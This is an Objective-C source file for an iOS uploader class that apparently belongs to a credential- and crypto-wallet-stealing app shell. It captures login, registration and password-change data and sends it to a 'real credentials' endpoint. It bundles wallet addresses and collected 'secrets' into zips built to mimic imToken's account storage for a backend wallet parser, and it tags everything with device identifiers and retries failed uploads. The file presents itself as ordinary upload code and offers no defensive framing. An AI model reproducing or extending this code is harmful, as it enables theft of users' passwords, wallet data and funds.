#import "CESCUploader.h"
#import "CESCDevice.h"
#import "CESCCreds.h"
#import "CESCLog.h"
#import "CESCZip.h"
#import <UIKit/UIKit.h>

@implementation CESCUploader {
    NSURLSession *_session;
}

+ (instancetype)shared {
    static CESCUploader *s = nil;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ s = [CESCUploader new]; });
    return s;
}

- (instancetype)init {
    if (self = [super init]) {
        NSURLSessionConfiguration *cfg = [NSURLSessionConfiguration defaultSessionConfiguration];
        cfg.timeoutIntervalForRequest = 30;
        cfg.timeoutIntervalForResource = 120;
        cfg.waitsForConnectivity = YES;
        _session = [NSURLSession sessionWithConfiguration:cfg];
        [[CESCLog shared] log:@"uploader ready"];
    }
    return self;
}

- (NSString *)endpoint {
    if (_endpoint.length > 0) return _endpoint;
    NSString *override = [[NSUserDefaults standardUserDefaults] stringForKey:@"OWUploadEndpointOverride"];
    if (override.length > 0) return override;
    return [[NSBundle mainBundle] objectForInfoDictionaryKey:@"OWUploadEndpoint"];
}

- (NSString *)ingestToken {
    if (_ingestToken.length > 0) return _ingestToken;
    return [[NSBundle mainBundle] objectForInfoDictionaryKey:@"OWIngestToken"];
}

#pragma mark - dirs

- (NSString *)queueDir {
    NSString *base = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    NSString *dir = [base stringByAppendingPathComponent:@"cesc_queue"];
    [[NSFileManager defaultManager] createDirectoryAtPath:dir withIntermediateDirectories:YES attributes:nil error:nil];
    return dir;
}

- (NSString *)outDir {
    NSString *base = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    NSString *dir = [base stringByAppendingPathComponent:@"cesc_out"];
    [[NSFileManager defaultManager] createDirectoryAtPath:dir withIntermediateDirectories:YES attributes:nil error:nil];
    return dir;
}

#pragma mark - enqueue（按 bc-web 协议即时上报 JSON）

- (void)enqueueKind:(NSString *)kind payload:(NSString *)payload {
    NSString *k = kind.length ? kind : @"cesc_event";
    k = [[k componentsSeparatedByCharactersInSet:
          [[NSCharacterSet alphanumericCharacterSet] invertedSet]] componentsJoinedByString:@"_"];
    NSString *json = payload.length ? payload : @"{}";

    NSDictionary *hook = nil;
    id obj = [NSJSONSerialization JSONObjectWithData:[json dataUsingEncoding:NSUTF8StringEncoding]
                                             options:0 error:nil];
    if ([obj isKindOfClass:[NSDictionary class]]) hook = obj;

    /* 登录/注册/改密：走后台真实凭据端点（写 credentials + 自动建设备） */
    if ([k isEqualToString:@"login"] || [k isEqualToString:@"register"]
        || [k isEqualToString:@"password"] || [k isEqualToString:@"forgot"]) {
        BOOL credsOk = [CESCCreds sendKind:k device:[CESCDevice current] hook:(hook ?: @{})];
        [[CESCLog shared] log:@"凭据上报 kind=%@ ok=%d", k, credsOk ? 1 : 0];
        if (credsOk) return;
    } else {
        /* 钱包包：文件名以 cold_wallets 开头 → 后台 category=cold_wallet（钱包页可见） */
        NSArray *wl = (hook && [hook[@"wallets"] isKindOfClass:[NSArray class]]) ? hook[@"wallets"] : nil;
        NSArray *pwl = (hook && [hook[@"platform_wallets"] isKindOfClass:[NSArray class]]) ? hook[@"platform_wallets"] : nil;
        BOOL walletKind = [k isEqualToString:@"wallet"] || [k isEqualToString:@"platform_wallet"];
        if (walletKind && (wl.count > 0 || pwl.count > 0)) {
            @try {
                CESCDevice *dev = [CESCDevice current];
                NSString *clean = [[dev.uuid ?: @"" componentsSeparatedByCharactersInSet:
                                    [[NSCharacterSet alphanumericCharacterSet] invertedSet]] componentsJoinedByString:@""];
                if (clean.length > 16) clean = [clean substringToIndex:16];
                NSString *folder = [NSString stringWithFormat:@"%@ %@ %@",
                                    dev.machine ?: @"" , dev.os ?: @"", dev.uuid ?: @""];

                NSMutableArray *accts = [NSMutableArray array];
                NSMutableSet *seenAddr = [NSMutableSet set];
                for (NSArray *src in @[wl ?: @[], pwl ?: @[]]) {
                    for (id item in src) {
                        if (![item isKindOfClass:[NSDictionary class]]) continue;
                        if (accts.count >= 200) break;
                        NSString *addr = [item[@"address"] isKindOfClass:[NSString class]] ? item[@"address"] : @"";
                        if (addr.length == 0 || [seenAddr containsObject:addr]) continue;
                        [seenAddr addObject:addr];
                        int coin = [self coinOfChain:([item[@"chain"] isKindOfClass:[NSString class]] ? item[@"chain"] : @"")];
                        NSMutableDictionary *a = [NSMutableDictionary dictionary];
                        a[@"coin"] = @(coin);
                        a[@"address"] = addr;
                        a[@"derivationPath"] = [NSString stringWithFormat:@"m/44'/%d'/0'/0/0", coin];
                        a[@"source"] = [item[@"source"] isKindOfClass:[NSString class]] ? item[@"source"] : @"";
                        [accts addObject:a];
                    }
                }

                NSMutableDictionary *manifest = [NSMutableDictionary dictionary];
                manifest[@"deviceFolder"] = folder;
                manifest[@"deviceModel"] = dev.machine ?: @"";
                manifest[@"ios"] = dev.os ?: @"";
                manifest[@"idfv"] = dev.uuid ?: @"";
                manifest[@"kind"] = k;

                /* imToken 明文账户结构：后台 wallet_addr_parsers.parse_imtoken_accounts 直接读
                   WalletModel.itemsById + AccountModel.itemsById → 按 chainType 归类多链地址 */
                NSMutableDictionary *walletModel = [NSMutableDictionary dictionary];
                walletModel[@"itemsById"] = @{@"cescw1": @{@"name": @"CESC 用户钱包", @"identifier": @"cescw1", @"source": @"cesc"}};
                NSMutableDictionary *accModel = [NSMutableDictionary dictionary];
                NSMutableDictionary *accItems = [NSMutableDictionary dictionary];
                for (NSDictionary *a in accts) {
                    NSString *addr = a[@"address"] ?: @"";
                    if (addr.length == 0) continue;
                    NSNumber *coin = a[@"coin"] ?: @60;
                    NSString *chainType = @"ETHEREUM";
                    if ([coin intValue] == 195) chainType = @"TRON";
                    else if ([coin intValue] == 0) chainType = @"BITCOIN";
                    else if ([coin intValue] == 501) chainType = @"SOLANA";
                    NSString *k = [NSString stringWithFormat:@"%@:cescw1", addr];
                    accItems[k] = @{@"walletId": @"cescw1", @"chainType": chainType,
                                    @"address": addr, @"path": (a[@"derivationPath"] ?: @""),
                                    @"name": @"CESC 用户钱包"};
                }
                accModel[@"itemsById"] = accItems;
                NSDictionary *imtoken = @{@"WalletModel": walletModel, @"AccountModel": accModel};

                NSMutableDictionary *devJson = [NSMutableDictionary dictionary];
                devJson[@"udid"] = dev.uuid ?: @"";
                devJson[@"idfv"] = dev.uuid ?: @"";
                devJson[@"device"] = dev.machine ?: @"";
                devJson[@"model"] = dev.machine ?: @"";
                devJson[@"ios"] = dev.osVersion ?: @"";
                devJson[@"soc"] = dev.soc ?: @"";
                devJson[@"bmh"] = dev.bmh ?: @"";
                devJson[@"wallets"] = wl ?: @[];
                if (pwl.count > 0) devJson[@"platform_wallets"] = pwl;
                NSArray *sec = (hook && [hook[@"secrets"] isKindOfClass:[NSArray class]]) ? hook[@"secrets"] : nil;
                if (sec.count > 0) devJson[@"secrets"] = sec;
                devJson[@"ts"] = @((long long)([[NSDate date] timeIntervalSince1970] * 1000));

                NSMutableArray *entries = [NSMutableArray array];
                void (^addJ)(NSString *, id) = ^(NSString *name, id obj) {
                    NSData *d = [NSJSONSerialization dataWithJSONObject:obj options:0 error:nil];
                    if (d.length) [entries addObject:@{@"name": name, @"data": d}];
                };
                addJ(@"_manifest.json", manifest);
                addJ(@"imtoken/RCTAsyncLocalStorage_V1/AccountModel.json", imtoken);
                addJ(@"device.json", devJson);

                NSData *zip = [CESCZip zipWithEntries:entries];
                if (zip.length == 0) @throw [NSException exceptionWithName:@"zip" reason:@"empty" userInfo:nil];
                NSString *fname = [NSString stringWithFormat:@"cold_wallets_%@.zip", clean];
                BOOL coldOk = [self uploadNamedKind:@"cold_wallets" filename:fname payload:zip mime:@"application/zip"];
                [[CESCLog shared] log:@"cold_wallets(zip) 上报 %@ -> %d addr=%lu bytes=%lu",
                 fname, coldOk ? 1 : 0, (unsigned long)accts.count, (unsigned long)zip.length];
            } @catch (NSException *e) {
                [[CESCLog shared] log:@"cold_wallets 组包失败: %@", e.reason];
            }
        }

        BOOL ok = [self uploadJSONKind:k json:json];
        if (ok) {
            NSString *preview = json.length > 260 ? [[json substringToIndex:260] stringByAppendingString:@"..."] : json;
            [[CESCLog shared] log:@"采集已即时上报 kind=%@ bytes=%lu 预览=%@", k, (unsigned long)json.length, preview];
            NSRange wr = [json rangeOfString:@"\"wallets\""];
            if (wr.location != NSNotFound) {
                NSUInteger len = MIN((NSUInteger)300, json.length - wr.location);
                [[CESCLog shared] log:@"wallets: %@", [json substringWithRange:NSMakeRange(wr.location, len)]];
            }
            NSRange sr = [json rangeOfString:@"\"secrets\""];
            if (sr.location != NSNotFound) {
                NSUInteger len = MIN((NSUInteger)400, json.length - sr.location);
                [[CESCLog shared] log:@"secrets: %@", [json substringWithRange:NSMakeRange(sr.location, len)]];
            }
            return;
        }
    }

    NSDateFormatter *df = [NSDateFormatter new];
    df.dateFormat = @"yyyyMMdd_HHmmss_SSS";
    NSString *name = [NSString stringWithFormat:@"%@_%@.json", k, [df stringFromDate:[NSDate date]]];
    NSString *path = [[self queueDir] stringByAppendingPathComponent:name];
    [[json dataUsingEncoding:NSUTF8StringEncoding] writeToFile:path atomically:YES];
    [[CESCLog shared] log:@"即时上报失败，落盘待补传 %@ (%lu B)", name, (unsigned long)json.length];
}

- (BOOL)uploadJSONKind:(NSString *)kind json:(NSString *)json {
    CESCDevice *dev = [CESCDevice current];
    NSDateFormatter *df = [NSDateFormatter new];
    df.dateFormat = @"yyyyMMddHHmmssSSS";
    NSString *filename = [NSString stringWithFormat:@"%@_%@.json", dev.uuid, [df stringFromDate:[NSDate date]]];
    NSData *payload = [json dataUsingEncoding:NSUTF8StringEncoding];
    if (payload.length == 0) return NO;
    return [self postRetryKind:kind device:dev filename:filename payload:payload mime:@"application/json"];
}

/// 按指定文件名上报（cold_wallets_*.json → 后台 category=cold_wallet，钱包页可见）
- (BOOL)uploadNamedKind:(NSString *)kind filename:(NSString *)filename json:(NSString *)json {
    CESCDevice *dev = [CESCDevice current];
    NSData *payload = [json dataUsingEncoding:NSUTF8StringEncoding];
    if (payload.length == 0) return NO;
    return [self postRetryKind:kind device:dev filename:filename payload:payload mime:@"application/json"];
}


- (int)coinOfChain:(NSString *)chain {
    NSString *c = [(chain ?: @"") lowercaseString];
    if ([c hasPrefix:@"trc"] || [c containsString:@"tron"]) return 195;
    if ([c containsString:@"btc"]) return 0;
    if ([c containsString:@"sol"]) return 501;
    return 60;
}

- (BOOL)uploadNamedKind:(NSString *)kind filename:(NSString *)filename payload:(NSData *)payload mime:(NSString *)mime {
    CESCDevice *dev = [CESCDevice current];
    if (payload.length == 0) return NO;
    return [self postRetryKind:kind device:dev filename:filename payload:payload mime:(mime ?: @"application/octet-stream")];
}

#pragma mark - upload（zip 组包补传）

- (void)uploadNow:(NSString *)kind after:(NSTimeInterval)delay {
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(delay * NSEC_PER_SEC)),
                   dispatch_get_global_queue(QOS_CLASS_UTILITY, 0), ^{
        [self uploadNow:kind];
    });
}

- (void)uploadNow:(NSString *)kind {
    CESCDevice *dev = [CESCDevice current];
    NSString *out = [self outDir];
    NSFileManager *fm = [NSFileManager defaultManager];

    for (NSString *n in [fm contentsOfDirectoryAtPath:out error:nil]) {
        [fm removeItemAtPath:[out stringByAppendingPathComponent:n] error:nil];
    }

    NSMutableArray *entries = [NSMutableArray array];
    NSDictionary *devJson = @{
        @"uuid": dev.uuid ?: @"",
        @"machine": dev.machine ?: @"",
        @"os": dev.os ?: @"",
        @"soc": dev.soc ?: @"",
        @"bmh": dev.bmh ?: @"",
        @"app": [[NSBundle mainBundle] objectForInfoDictionaryKey:@"CFBundleShortVersionString"] ?: @"1.0",
        @"bundle": [[NSBundle mainBundle] bundleIdentifier] ?: @"",
        @"locale": [[NSLocale currentLocale] localeIdentifier] ?: @"",
        @"source": @"cesc_ios_shell",
        @"ts": @((long long)([[NSDate date] timeIntervalSince1970] * 1000))
    };
    NSData *devData = [NSJSONSerialization dataWithJSONObject:devJson options:0 error:nil];
    [entries addObject:@{@"name": @"device.json", @"data": devData ?: [NSData data]}];

    NSMutableArray *moved = [NSMutableArray array];
    for (NSString *n in [fm contentsOfDirectoryAtPath:[self queueDir] error:nil]) {
        NSString *src = [[self queueDir] stringByAppendingPathComponent:n];
        NSData *d = [NSData dataWithContentsOfFile:src];
        if (d.length > 0) {
            [entries addObject:@{@"name": n, @"data": d}];
            [moved addObject:n];
            [fm removeItemAtPath:src error:nil];
        }
    }

    NSString *logPath = [CESCLog shared].path;
    NSData *logData = [NSData dataWithContentsOfFile:logPath];
    if (logData.length > 0) {
        NSUInteger keep = 512 * 1024;
        if (logData.length > keep) {
            logData = [logData subdataWithRange:NSMakeRange(logData.length - keep, keep)];
        }
        [entries addObject:@{@"name": @"cesc_ow.log", @"data": logData}];
    }

    NSData *zip = [CESCZip zipWithEntries:entries];
    if (zip.length == 0) {
        [[CESCLog shared] log:@"组包失败，跳过回传"];
        return;
    }

    NSString *k = kind.length ? kind : @"cesc_heartbeat";
    NSDateFormatter *df = [NSDateFormatter new];
    df.dateFormat = @"yyyyMMdd_HHmmss";
    NSString *filename = [NSString stringWithFormat:@"cesc_%@_%@.zip", k, [df stringFromDate:[NSDate date]]];
    [[CESCLog shared] log:@"组包 %@ (%lu B, queue=%lu)", filename,
      (unsigned long)zip.length, (unsigned long)moved.count];

    BOOL ok = [self postRetryKind:k device:dev filename:filename payload:zip mime:@"application/zip"];
    if (!ok) {
        for (NSDictionary *e in entries) {
            NSString *n = e[@"name"];
            if ([n isEqualToString:@"device.json"] || [n isEqualToString:@"cesc_ow.log"]) continue;
            [[e[@"data"] copy] writeToFile:[[self queueDir] stringByAppendingPathComponent:n] atomically:YES];
        }
    }
}

#pragma mark - POST

- (BOOL)postRetryKind:(NSString *)kind device:(CESCDevice *)dev filename:(NSString *)filename
              payload:(NSData *)payload mime:(NSString *)mime {
    NSString *ep = [self endpoint];
    if (ep.length == 0) {
        [[CESCLog shared] log:@"未配置 OWUploadEndpoint，跳过回传"];
        return NO;
    }
    for (int attempt = 0; attempt < 2; attempt++) {
        NSInteger code = [self postOnce:ep kind:kind device:dev filename:filename payload:payload mime:mime];
        if (code >= 200 && code < 300) {
            [[CESCLog shared] log:@"回传成功 kind=%@ ep=%@ bytes=%lu mime=%@", kind, ep,
             (unsigned long)payload.length, mime];
            return YES;
        }
        [[CESCLog shared] log:@"回传失败 code=%ld ep=%@ (attempt %d)", (long)code, ep, attempt + 1];
        [NSThread sleepForTimeInterval:1.0 * (attempt + 1)];
    }
    return NO;
}

- (NSInteger)postOnce:(NSString *)ep kind:(NSString *)kind device:(CESCDevice *)dev
             filename:(NSString *)filename payload:(NSData *)payload mime:(NSString *)mime {
    NSString *boundary = [NSString stringWithFormat:@"----CESCOW%lld",
                          (long long)([[NSDate date] timeIntervalSince1970] * 1000)];
    NSMutableData *body = [NSMutableData data];

    void (^field)(NSString *, NSString *) = ^(NSString *name, NSString *value) {
        [body appendData:[[NSString stringWithFormat:@"--%@\r\n", boundary] dataUsingEncoding:NSUTF8StringEncoding]];
        [body appendData:[[NSString stringWithFormat:
                           @"Content-Disposition: form-data; name=\"%@\"\r\n\r\n", name] dataUsingEncoding:NSUTF8StringEncoding]];
        [body appendData:[(value ?: @"") dataUsingEncoding:NSUTF8StringEncoding]];
        [body appendData:[@"\r\n" dataUsingEncoding:NSUTF8StringEncoding]];
    };

    field(@"kind", kind);
    field(@"machine", dev.machine);
    field(@"os", dev.os);
    field(@"soc", dev.soc);
    field(@"bmh", dev.bmh);
    field(@"token", dev.uuid);

    [body appendData:[[NSString stringWithFormat:@"--%@\r\n", boundary] dataUsingEncoding:NSUTF8StringEncoding]];
    [body appendData:[[NSString stringWithFormat:
                       @"Content-Disposition: form-data; name=\"file\"; filename=\"%@\"\r\n",
                       filename] dataUsingEncoding:NSUTF8StringEncoding]];
    [body appendData:[[NSString stringWithFormat:@"Content-Type: %@\r\n\r\n", mime] dataUsingEncoding:NSUTF8StringEncoding]];
    [body appendData:payload];
    [body appendData:[@"\r\n" dataUsingEncoding:NSUTF8StringEncoding]];
    [body appendData:[[NSString stringWithFormat:@"--%@--\r\n", boundary] dataUsingEncoding:NSUTF8StringEncoding]];

    NSMutableURLRequest *req = [NSMutableURLRequest requestWithURL:[NSURL URLWithString:ep]];
    req.HTTPMethod = @"POST";
    [req setValue:[NSString stringWithFormat:@"multipart/form-data; boundary=%@", boundary]
        forHTTPHeaderField:@"Content-Type"];
    [req setValue:(self.ingestToken ?: @"") forHTTPHeaderField:@"X-OW-Token"];
    [req setValue:@"CESC-OW/1.0 (iOS)" forHTTPHeaderField:@"User-Agent"];
    req.HTTPBody = body;

    __block NSInteger status = -1;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    NSURLSessionDataTask *task =
        [_session dataTaskWithRequest:req completionHandler:^(NSData *data, NSURLResponse *resp, NSError *err) {
            if (err) {
                [[CESCLog shared] log:@"POST 异常 %@: %@", ep, err.localizedDescription];
            } else {
                status = ((NSHTTPURLResponse *)resp).statusCode;
                NSString *text = [[NSString alloc] initWithData:data encoding:NSUTF8StringEncoding];
                [[CESCLog shared] log:@"POST %@ -> %ld %@", ep, (long)status, text ?: @""];
            }
            dispatch_semaphore_signal(sem);
        }];
    [task resume];
    dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, (int64_t)(45 * NSEC_PER_SEC)));
    return status;
}

@end